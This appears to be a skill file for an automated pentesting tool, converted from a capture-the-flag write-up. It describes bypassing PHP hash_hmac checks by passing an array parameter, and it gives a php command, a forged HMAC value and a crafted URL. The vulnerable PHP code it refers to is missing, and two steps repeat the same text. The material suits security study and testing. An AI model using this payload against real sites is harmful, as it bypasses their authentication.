---
id: challenge-php-hash-hmac-bypass-3812fc
name: php hash hmac bypass
description: If the website uses hash_hmac function on PHP as below, we can bypass by injecting parameters. When executing the following command, the hash_hmac returns false.
category: pwn
triggers: [php hash hmac bypass, general, unknown, php, hash, hmac, bypass]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-cb19f28a78eb
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# php hash hmac bypass

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-cb19f28a78eb.json` (`TECH-20ACCED8308C5B06`)
**Source validation:** `imported`

## When to use

- php hash hmac bypass
- general
- Unknown

## Steps

### 1. Investigation

If the website uses hash_hmac function on PHP as below, we can bypass by injecting parameters. When executing the following command, the hash_hmac returns false.

**Expected:** returns false.

### 2. Investigation (command 2)

If the website uses hash_hmac function on PHP as below, we can bypass by injecting parameters. When executing the following command, the hash_hmac returns false.

```bash
php -r "echo hash_hmac('sha256', Array(), 'secret')==false;"

# Output
PHP Warning:  hash_hmac() expects parameter 2 to be string, array given in Command line code on line 1
1
```

**Expected:** returns false.

### 3. Exploitation

Create a Hmac hash by running below. In the above PHP script, $hmac needs to be the same as the parameter values of hmac. So put the output hmac value into the paramter "hmac" and the second arguments ("example.com") into the host parameter.

```bash
https://example.com/?nonce[]=&hmac=8e35e0a8e5a18b6ef04598dff384c65adf5aced1a1d530b17f86e92eeb9372a8&host=example.com
```

**Expected:** php -r "echo hash_hmac('sha256', 'example.com', false)" # Output 8e35e0a8e5a18b6ef04598dff384c65adf5aced1a1d530b17f86e92eeb9372a8

## Placeholders to review

`PHP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
